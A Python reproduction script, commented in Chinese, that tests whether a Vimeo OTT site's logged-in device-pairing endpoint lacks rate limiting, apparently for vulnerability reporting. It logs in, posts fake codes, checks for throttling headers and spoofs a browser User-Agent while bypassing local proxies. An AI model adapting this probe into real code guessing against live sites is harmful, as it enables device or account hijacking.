#!/usr/bin/env python3
# Vimeo OTT 白标站 /activate.json 认证态配对码校验无速率限制 —— 复现脚本
# 用法: python3 vimeo_ott_activate_no_ratelimit.py https://watch.bands.com <email> <password> [interval]
# 只投明显无效的假码，不遍历真实码段；每次请求间隔 >=3s。

import sys, time, json, re
import requests

base = sys.argv[1].rstrip('/')
email = sys.argv[2]
password = sys.argv[3]
interval = float(sys.argv[4]) if len(sys.argv) > 4 else 3.5

s = requests.Session()
s.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Accept-Language": "en-US,en;q=0.9",
})
s.trust_env = False  # 避免本机代理把请求拉回边缘 WAF / 记录代理

# 1) 取匿名会话 + CSRF（两者必须同源同会话）
r = s.get(base + "/login", timeout=20)
m = re.search(r'<meta name="csrf-token" content="([^"]+)"', r.text)
if not m:
    print("[-] 未取到 csrf-token，检查页面结构/是否被挑战页拦截")
    sys.exit(1)
csrf = m.group(1)
print(f"[*] csrf={csrf[:8]}... cookies={list(s.cookies.keys())}")

H = {
    "Content-Type": "application/json",
    "X-CSRF-Token": csrf,
    "X-Requested-With": "XMLHttpRequest",
    "Origin": base,
    "Referer": base + "/login",
}

# 2) 登录拿认证态（未认证时 POST /activate.json 一律 401 空体）
r = s.post(base + "/login.json",
           data=json.dumps({"email": email, "password": password, "redesign_login": 1}),
           headers=H, timeout=20)
print(f"[*] login.json -> {r.status_code} len={len(r.content)} {r.text[:200]}")
if r.status_code != 200:
    print("[-] 登录失败：换自建账号或检查 CSRF/session 是否同源")
    sys.exit(1)

def probe(label, body):
    t0 = time.time()
    r = s.post(base + "/activate.json",
               data=json.dumps(body) if body is not None else "",
               headers=H, timeout=20)
    dt = time.time() - t0
    ra = r.headers.get("Retry-After")
    rl = {k: v for k, v in r.headers.items() if "ratelimit" in k.lower()}
    print(f"{label:18s} {r.status_code}|{len(r.content)}|{r.text[:90]!r} "
          f"t={dt:.2f}s Retry-After={ra} ratelimit={rl}")
    return r.status_code, len(r.content), r.text

print("[*] ---- 认证态无效码连投（同格式） ----")
for i in range(10):
    probe(f"auth-0000-0000#{i+1}", {"code": "0000-0000", "redesign_login": 1})
    time.sleep(interval)

print("[*] ---- 格式非法 / 非数字 ----")
for i in range(2):
    probe(f"auth-ZZZZ-ZZZZ#{i+1}", {"code": "ZZZZ-ZZZZ", "redesign_login": 1})
    time.sleep(interval)

print("[*] ---- 空 body ----")
for i in range(2):
    probe(f"auth-EMPTY#{i+1}", None)
    time.sleep(interval)

print("""
判定清单（四条全中 => 缺失速率限制/锁定/退避）:
 1. 全部 401，content-length 与 message 逐字相同
 2. 无 429 / Retry-After / x-ratelimit / 锁定文案
 3. 响应时间不随次数单调递增
 4. 非数字与空 body 的响应 == 合法格式码的响应（无格式级预过滤/计数）
若出现 200 且 body 含设备/订阅信息 => 撞到真实码，立即停止（会真实配对）。
""")
